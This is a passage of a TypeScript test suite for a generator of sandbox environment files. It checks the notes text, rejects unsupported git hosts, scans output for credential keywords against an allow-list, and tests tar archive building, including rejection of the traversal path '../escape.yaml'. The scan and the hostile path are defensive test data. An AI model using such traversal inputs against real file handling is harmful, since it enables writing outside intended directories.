    // whose environment it is, what its disk holds, and what each sandbox clones itself
    expect(notes).toContain(`Claw org \`${TEST_CLAW_ORG}\`. Every sandbox of this environment can read the code of these repositories`);
    expect(at("- git.example.net/acme/web, branch `main`\n- github.com/acme-org/shared-lib, branch `release/1.x`\n")).toBeLessThan(at("## Add and apply, in this order"));
    // what its sandboxes may do with a repository is not in the files: an approved change can switch it later
    expect(notes).not.toMatch(/read and write|read only|can push/i);
    expect(at("On the disk, cloned by the builder, with their npm packages installed:\n\n- github.com/acme-org/shared-lib, in `shared`")).toBeLessThan(at("## Add and apply, in this order"));
    expect(notes).toContain("Each sandbox clones these when it starts, through the git gateway, which holds the organization's own login; no package is installed for them in advance:\n\n- git.example.net/acme/web, in `web`: it is on git.example.net, not on GitHub");
    expect(notes).toContain("`clone` runs first and is the only one with git.");
    expect(notes).not.toMatch(/build note|verb `get` on `jobs`|Once per cluster/i);
  });

  it("refuses a repository on a git host the gateway does not serve", () => {
    expect(() => generate({ repos: [{ url: "https://gitlab.example.org/acme/web.git", branch: "main", access: "r" }] })).toThrow("the git gateway does not serve gitlab.example.org");
  });

  it("names nothing to sign in with in any file: no Secret, no ssh, no key, no token, no private key", () => {
    // the only places these words may stand, each a fixed text of the generator and none a login
    const allowed = [
      // the pod field that keeps the cluster's own login out of a pod
      /automountServiceAccountToken: false/g,
      // a sandbox's git sends these address forms to the gateway (gitAddressStarts)
      /GIT_CONFIG_KEY_\d+/g,
      /ssh:\/\/git@github\.com\//g,
      /ssh:\/\/git@ssh\.git\.example\.net\//g,
      // a YAML list item of a ConfigMap, a CA and a toleration: the field is named "key"
      /^\s*- key: (?:prebake\.sh|ca\.crt|workload)$/gm,
      /^\s*key: ca\.crt$/gm,
      // the build step refuses a disk with an .ssh folder or a key file on it
      /an \.ssh folder is on this disk/g,
      /a key file is on this disk/g,
      // the boot script's own note: a sandbox's git goes through the gateway
      /no key in this sandbox/g,
      /\$WORKSPACE\/\.ssh/g,
    ];
    for (const visibility of [TEST_VISIBILITY, new Map([["github.com/acme-org/shared-lib", "private"]])] as RepoVisibility[]) {
      for (const network of ["package-sites", "none"] as const) {
        const set = generate({ network }, visibility);
        for (const file of set.files) {
          const rest = allowed.reduce((text, pattern) => text.replace(pattern, ""), file.content);
          expect(rest.match(/secret|ssh|\bkey|token|BEGIN/gi) ?? [], file.path).toEqual([]);
        }
      }
    }
  });
});

describe("the download", () => {
  it("is a tar file that holds every file, byte for byte", () => {
    const set = generate();
    const archive = tarArchive(set.files, new Date("2026-12-14T00:00:00Z"));
    expect(archive.length % 512).toBe(0);
    let offset = 0;
    const read: Array<{ path: string; content: string }> = [];
    while (archive[offset] !== 0) {
      const header = archive.subarray(offset, offset + 512);
      const text = (from: number, length: number) => header.subarray(from, from + length).toString("utf8").replace(/\0.*$/, "");
      const size = parseInt(text(124, 12), 8);
      const stored = parseInt(text(148, 8), 8);
      const blank = Buffer.from(header);
      blank.fill(" ", 148, 156);
      expect(blank.reduce((sum, byte) => sum + byte, 0)).toBe(stored);
      expect(text(257, 5)).toBe("ustar");
      read.push({ path: `${text(345, 155)}/${text(0, 100)}`, content: archive.subarray(offset + 512, offset + 512 + size).toString("utf8") });
      offset += 512 + Math.ceil(size / 512) * 512;
    }
    expect(read).toEqual(set.files.map((file) => ({ path: file.path, content: file.content })));
    expect(tarArchive(set.files, new Date("2026-12-14T00:00:00Z")).equals(archive)).toBe(true);
    expect(() => tarArchive([{ path: "../escape.yaml", content: "" }], new Date(0))).toThrow();
  });
});
